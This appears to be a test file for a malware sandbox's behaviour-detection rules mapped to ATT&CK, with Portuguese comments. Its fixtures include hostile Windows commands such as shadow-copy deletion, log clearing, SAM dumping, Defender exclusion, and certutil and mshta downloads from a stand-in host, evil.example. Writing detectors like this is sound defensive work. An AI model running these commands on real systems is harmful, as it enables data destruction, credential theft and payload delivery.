import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { test } from 'node:test';

import { findTechnique } from '../../src/lib/attack';
import {
  attackMatrix,
  BEHAVIOR_RULES,
  type BehaviorEvent,
  behaviorsOf,
  CALL_RULES,
  NETWORK_RULES,
  SCRIPT_RULES,
} from '../../src/lib/behavior';

// Assinaturas de comportamento (lib/behavior.ts): o que casa, o que nao pode casar, e o dicionario.

let n = 0;
const ev = (eventId: number, data: Record<string, string>): BehaviorEvent => ({
  eventId,
  time: new Date(Date.UTC(2026, 10, 13, 12, 0, n++)),
  image: data.Image ?? 'D:\\fatura.exe',
  data: { ProcessId: '9', ...data },
});
const run = (CommandLine: string, Image = 'C:\\Windows\\System32\\cmd.exe') =>
  ev(1, { CommandLine, Image });
const file = (TargetFilename: string) => ev(11, { TargetFilename });
const reg = (TargetObject: string, Details = 'x') =>
  ev(13, { TargetObject, Details, EventType: 'SetValue' });
const dns = (QueryName: string) => ev(22, { QueryName });
const net = (DestinationIp: string, DestinationPort: string) =>
  ev(3, { DestinationIp, DestinationPort });
const ids = (...events: BehaviorEvent[]) => behaviorsOf(events).map((b) => b.id);

test('toda técnica existe no ATT&CK embutido e todo comportamento tem frase no dicionário', () => {
  const dictionary = readFileSync(`${__dirname}/../../../web/src/i18n/behavior.ts`, 'utf8');
  const rules = [...BEHAVIOR_RULES, ...NETWORK_RULES, ...SCRIPT_RULES, ...CALL_RULES];
  for (const rule of rules) {
    for (const id of rule.techniques) assert.ok(findTechnique(id), `${rule.id}: ${id}`);
    assert.match(dictionary, new RegExp(`^  ${rule.id}: \\[`, 'm'), rule.id);
  }
  assert.equal(new Set(rules.map((r) => r.id)).size, rules.length);
});

const LINUX = /^(?:linux|sshKeys$|ldPreload$|kernelModule$|reverseShell$)/;
const POSITIVE: [string, BehaviorEvent[]][] = [
  [
    'officeRuns',
    [
      ev(1, {
        Image: 'C:\\Windows\\System32\\cmd.exe',
        ParentImage: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE',
        CommandLine: 'cmd /c calc',
      }),
    ],
  ],
  [
    'disablesUpdates',
    [reg('HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU\\NoAutoUpdate')],
  ],
  ['editsHosts', [file('C:\\Windows\\System32\\drivers\\etc\\hosts')]],
  ['wifiPasswords', [run('netsh wlan show profile name="casa" key=clear')]],
  [
    'appInitDll',
    [
      reg(
        'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs',
        'C:\\x.dll',
      ),
    ],
  ],
  [
    'browserExtension',
    [
      file(
        'C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Extensions\\abc\\1\\m.js',
      ),
    ],
  ],
  ['hiddenPowershell', [run('powershell -w hidden -c calc')]],
  ['decodesFile', [run('certutil -decode a.txt a.exe')]],
  [
    'compilesCode',
    [run('csc.exe /out:a.exe a.cs', 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe')],
  ],
  [
    'runsCopy',
    [
      ev(1, { Image: 'D:\\fatura.exe', Hashes: `MD5=1,SHA256=${'AB'.repeat(32)}` }),
      ev(1, { Image: 'C:\\Users\\a\\x.exe', Hashes: `SHA256=${'ab'.repeat(32)}` }),
    ],
  ],
  ['hidesFiles', [run('attrib +h +s C:\\Users\\a\\x.exe')]],
  ['changesPermissions', [run('icacls . /grant Everyone:F /T /C /Q')]],
  ['hidesInStream', [ev(15, { TargetFilename: 'C:\\Users\\a\\nota.txt:carga.exe' })]],
  ['scansNetwork', Array.from({ length: 10 }, (_, i) => net(`10.0.0.${i + 1}`, '445'))],
  ['directIp', [net('45.9.9.9', '443')]],
  ['deleteBackups', [run('vssadmin.exe Delete Shadows /All /Quiet')]],
  ['deleteBackups', [run('wmic shadowcopy delete')]],
  ['massEncrypt', Array.from({ length: 15 }, (_, i) => file(`C:\\Users\\a\\n${i}.docx.lokd`))],
  ['ransomNote', [file('C:\\Users\\a\\Desktop\\HOW_TO_DECRYPT.txt')]],
  ['changeWallpaper', [reg('HKU\\S-1\\Control Panel\\Desktop\\Wallpaper')]],
  ['stopServices', [run('net stop "SQL Server"')]],
  ['disableDefender', [run('powershell Add-MpPreference -ExclusionPath C:\\')]],
  [
    'disableDefender',
    [
      reg(
        'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware',
        'DWORD (0x00000001)',
      ),
    ],
  ],
  ['changeFirewall', [run('netsh advfirewall firewall add rule name=x dir=in action=allow')]],
  ['clearLogs', [run('wevtutil cl Security')]],
  ['bypassUac', [reg('HKU\\S-1_Classes\\ms-settings\\shell\\open\\command\\(Default)')]],
  ['rootCertificate', [run('certutil -addstore -f root ca.cer')]],
  [
    'readLsass',
    [ev(10, { TargetImage: 'C:\\Windows\\System32\\lsass.exe', GrantedAccess: '0x1410' })],
  ],
  ['dumpSam', [run('reg save HKLM\\SAM C:\\sam')]],
  ['browserCredentials', [file('C:\\Users\\a\\AppData\\Local\\Temp\\Login Data.tmp')]],
  ['injectThread', [ev(8, { TargetImage: 'C:\\Windows\\explorer.exe' })]],
  ['tamperProcess', [ev(25, { Image: 'C:\\x.exe', Type: 'Image is replaced' })]],
  ['autorun', [reg('HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd')]],
  [
    'autorun',
    [
      file(
        'C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk',
      ),
    ],
  ],
  ['winlogon', [reg('HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell')]],
  ['scheduledTask', [run('schtasks /create /tn upd /tr C:\\a.exe /sc onlogon')]],
  ['createService', [run('sc.exe create upd binPath= C:\\a.exe')]],
  ['wmiSubscription', [ev(20, { Destination: 'C:\\a.exe' })]],
  [
    'hijackDebugger',
    [reg('HKLM\\SOFTWARE\\x\\Image File Execution Options\\sethc.exe\\Debugger', 'cmd.exe')],
  ],
  ['createUser', [run('net user suporte Senha1 /add')]],
  ['obfuscatedPowershell', [run('powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A')]],
  ['downloadTool', [run('certutil -urlcache -f http://evil.example/a.exe a.exe')]],
  ['windowsProxy', [run('mshta.exe http://evil.example/a.hta')]],
  ['runDropped', [file('C:\\Temp\\b.exe'), run('b', 'C:\\Temp\\b.exe')]],
  ['dropExecutable', [file('C:\\Temp\\b.dll')]],
  ['fakeSystemFile', [file('C:\\Users\\a\\AppData\\Roaming\\svchost.exe')]],
  [
    'deleteItself',
    [run('"D:\\fatura.exe"', 'D:\\fatura.exe'), run('cmd /c ping 1 & del "D:\\fatura.exe"')],
  ],
  ['loadDriver', [file('C:\\Windows\\Temp\\rw.sys')]],
  ['delayExecution', [run('timeout /t 60')]],
  ['recon', [run('whoami /all'), run('systeminfo'), run('net view /all')]],
  [
    'securityProducts',
    [run('wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get')],
  ],
  ['externalIp', [dns('api.ipify.org')]],
  ['tor', [dns('abc.onion')]],
  ['publicService', [dns('api.telegram.org')]],
  ['dynamicDns', [dns('c2.duckdns.org')]],
  ['cryptoMiner', [run('a.exe -o stratum+tcp://x:3333')]],
  ['oddPort', [net('8.8.4.4', '4444')]],
  ['contactsInternet', [net('8.8.4.4', '443')]],
];

test('cada comportamento é reconhecido', () => {
  for (const [id, events] of POSITIVE) assert.ok(ids(...events).includes(id), id);
  const covered = new Set(POSITIVE.map(([id]) => id));
  assert.deepEqual(
    // As do Linux tem o proprio teste (sandbox-linux.test.ts).
    BEHAVIOR_RULES.map((r) => r.id).filter((id) => !covered.has(id) && !LINUX.test(id)),
    [],
  );
});

test('uso comum do Windows não vira comportamento', () => {
  assert.deepEqual(
    ids(
      run('"D:\\fatura.exe"', 'D:\\fatura.exe'),
      run('whoami'),
      run('vssadmin list shadows'),
      run('schtasks /query'),
      run('sc query windefend'),
      run('net user'),
      run('powershell -ExecutionPolicy Bypass -File a.ps1'),
      run('cmd /c del C:\\Temp\\log.txt'),
      run('explorer', 'C:\\Windows\\explorer.exe'),
      run('svchost', 'C:\\Windows\\System32\\svchost.exe'),
      ev(10, { TargetImage: 'C:\\Windows\\System32\\lsass.exe', GrantedAccess: '0x1000' }),
      file('C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data'),
      file('C:\\Users\\a\\AppData\\Local\\Temp\\__PSScriptPolicyTest_a.ps1'),
      file('C:\\Users\\a\\n.docx.lokd'),
      reg('HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableX', 'DWORD (0x00000000)'),
      reg(
        'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA',
        'DWORD (0x00000001)',
      ),
      net('10.0.0.5', '4444'),
      net('10.0.0.5', '445'),
      dns('settings-win.data.microsoft.com'),
      ev(15, { TargetFilename: 'C:\\Users\\a\\x.exe:Zone.Identifier' }),
      run('attrib -r C:\\Temp\\a.txt'),
      run('icacls C:\\Temp'),
      reg(
        'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs',
        '(Empty)',
      ),
      // O PowerShell compila por conta propria (Add-Type).
      ev(1, {
        Image: 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe',
        ParentImage: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        CommandLine: 'csc.exe /noconfig @a.cmdline',
      }),
    ),
    [],
  );
});

test('endereço que o DNS respondeu não é conexão direta, mesmo registrado depois', () => {
  const list = ids(
    net('45.9.9.9', '443'),
    ev(22, { QueryName: 'site.com', QueryResults: 'type:  5 cdn.net;::ffff:45.9.9.9;' }),
  );
  assert.ok(list.includes('contactsInternet') && !list.includes('directIp'), list.join());
  // Na internet simulada, o endereco inventado pelo gateway.
  assert.ok(!ids(net('198.18.0.22', '443')).includes('directIp'));
});

test('provas sem repetir, no máximo 5, e o mais grave primeiro', () => {
  const list = behaviorsOf([
    net('8.8.4.4', '443'),
    net('8.8.4.4', '443'),
    ...Array.from({ length: 7 }, (_, i) => file(`C:\\Temp\\${i}.exe`)),
    run('wevtutil cl System'),
  ]);
  assert.deepEqual(
    list.map((b) => [b.id, b.count, b.evidence.length]),
    [
      ['clearLogs', 1, 1],
      ['dropExecutable', 7, 5],
      ['directIp', 1, 1],
      ['contactsInternet', 1, 1],
    ],
  );
  assert.equal(list[1].evidence[0].pid, 9);
});

test('matriz: junta as técnicas dos comportamentos e do Sigma', () => {
  const matrix = attackMatrix(behaviorsOf([run('wevtutil cl System')]), [
    { title: 'Regra A', techniques: ['T1685.005', 'T1033'] },
    { title: 'Regra A', techniques: ['T1033'] },
  ]);
  assert.deepEqual(matrix, [
    { id: 'T1033', behaviors: [], sigma: ['Regra A'] },
    { id: 'T1685.005', behaviors: ['clearLogs'], sigma: ['Regra A'] },
  ]);
});
